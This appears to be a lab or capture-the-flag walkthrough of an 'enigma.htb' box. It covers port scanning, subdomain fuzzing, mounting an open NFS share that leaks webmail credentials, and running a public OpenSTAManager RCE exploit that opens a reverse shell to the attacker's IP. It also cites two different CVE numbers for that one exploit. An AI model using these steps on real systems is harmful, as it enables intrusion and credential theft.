


```
gabriel@linux-mint:~$ nmap -sC -sV 10.129.239.191

PORT     STATE SERVICE  VERSION
22/tcp   open  ssh      OpenSSH 9.6p1 Ubuntu 3ubuntu13.16 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey: 
|   256 0c:4b:d2:76:ab:10:06:92:05:dc:f7:55:94:7f:18:df (ECDSA)
|_  256 2d:6d:4a:4c:ee:2e:11:b6:c8:90:e6:83:e9:df:38:b0 (ED25519)
80/tcp   open  http     nginx 1.24.0 (Ubuntu)
|_http-title: Did not follow redirect to http://enigma.htb/
|_http-server-header: nginx/1.24.0 (Ubuntu)
110/tcp  open  pop3     Dovecot pop3d
|_pop3-capabilities: PIPELINING UIDL RESP-CODES CAPA SASL AUTH-RESP-CODE TOP STLS
| ssl-cert: Subject: commonName=enigma
| Subject Alternative Name: DNS:enigma
| Not valid before: 2026-02-18T20:33:33
|_Not valid after:  2036-02-16T20:33:33
|_ssl-date: TLS randomness does not represent time
111/tcp  open  rpcbind  2-4 (RPC #100000)
|_rpcinfo: ERROR: Script execution failed (use -d to debug)
143/tcp  open  imap     Dovecot imapd (Ubuntu)
|_ssl-date: TLS randomness does not represent time
|_imap-capabilities: more listed post-login have IDLE ENABLE Pre-login IMAP4rev1 LOGINDISABLEDA0001 STARTTLS OK capabilities SASL-IR LOGIN-REFERRALS LITERAL+ ID
| ssl-cert: Subject: commonName=enigma
| Subject Alternative Name: DNS:enigma
| Not valid before: 2026-02-18T20:33:33
|_Not valid after:  2036-02-16T20:33:33
993/tcp  open  ssl/imap Dovecot imapd (Ubuntu)
|_ssl-date: TLS randomness does not represent time
|_imap-capabilities: more post-login have IDLE listed SASL-IR IMAP4rev1 Pre-login OK ENABLE capabilities AUTH=PLAINA0001 LOGIN-REFERRALS LITERAL+ ID
| ssl-cert: Subject: commonName=enigma
| Subject Alternative Name: DNS:enigma
| Not valid before: 2026-02-18T20:33:33
|_Not valid after:  2036-02-16T20:33:33
995/tcp  open  ssl/pop3 Dovecot pop3d
|_pop3-capabilities: PIPELINING UIDL RESP-CODES CAPA SASL(PLAIN) USER TOP AUTH-RESP-CODE
| ssl-cert: Subject: commonName=enigma
| Subject Alternative Name: DNS:enigma
| Not valid before: 2026-02-18T20:33:33
|_Not valid after:  2036-02-16T20:33:33
|_ssl-date: TLS randomness does not represent time
2049/tcp open  nfs      3-4 (RPC #100003)
```



```
gabriel@linux-mint:~$ echo '10.129.239.191 enigma.htb' | sudo tee -a /etc/hosts
```



![[Pasted image 20261223125736.png]]



```
gabriel@linux-mint:~$ ffuf -u http://enigma.htb/ -w /usr/share/SecLists/Discovery/DNS/subdomains-top1million-110000.txt -H 'Host: FUZZ.enigma.htb' -fs 154

mail001                 [Status: 200, Size: 5327, Words: 366, Lines: 97, Duration: 341ms]

```



```
gabriel@linux-mint:~$ echo '10.129.239.191 mail001.enigma.htb' | sudo tee -a /etc/hosts
```



![[Pasted image 20261223130653.png]]



```
gabriel@linux-mint:~$ showmount -e 10.129.239.191

Export list for 10.129.239.191:
/srv/nfs/onboarding *
```



```
gabriel@linux-mint:~$ sudo mkdir /mnt/new_back

gabriel@linux-mint:~$ sudo mount -t nfs -o nolock 10.129.239.191:/srv/nfs/onboarding /mnt/new_back

gabriel@linux-mint:~$ cd /mnt/new_back

gabriel@linux-mint:/mnt/new_back$ ls

New_Employee_Access.pdf

gabriel@linux-mint:/mnt/new_back$ cat New_Employee_Access.pdf

%PDF-1.3 
1 0 obj << 
...
```



```
gabriel@linux-mint:/mnt/new_back$ pdftotext /mnt/new_back/New_Employee_Access.pdf -

Enigma Corp
IT Department - New Employee System Access

Employee:

Kevin Mitchell

Department:

Operations

Provisioned by:

IT Department

Date:

2024-03-01

Webmail Access
URL:

http://mail001.enigma.htb

Username:

kevin

Password:

Enigma2024!

Please change your password upon first login.
For support contact: it@enigma.htb
This document contains confidential internal information intended solely for the recipient.
Unauthorized access, disclosure, or distribution is strictly prohibited.
Generated automatically by Enigma Corp Identity Management System.
```



![[Pasted image 20261223125622.png]]



![[Pasted image 20261223130505.png]]


```
gabriel@linux-mint:~$ echo '10.129.239.191 support_001.enigma.htb' | sudo tee -a /etc/hosts
```



![[Pasted image 20261223130959.png]]

CVE-2026-27012

```
gabriel@linux-mint:~$ git clone https://github.com/b0ySie7e/OpenSTAManager-RCE-Exploit-CVE-2026-38751

gabriel@linux-mint:~$ cd OpenSTAManager-RCE-Exploit-CVE-2026-38751

gabriel@linux-mint:~$ cargo build --release

gabriel@linux-mint:~$ ./target/release/openstamanager-rce-exploit --url http://support_001.enigma.htb -U admin -P Ne3s4rtars78s --lhost 10.10.16.32 --lport 4444

www-data@enigma:~/html/openstamanager/modules/shell$ 
```
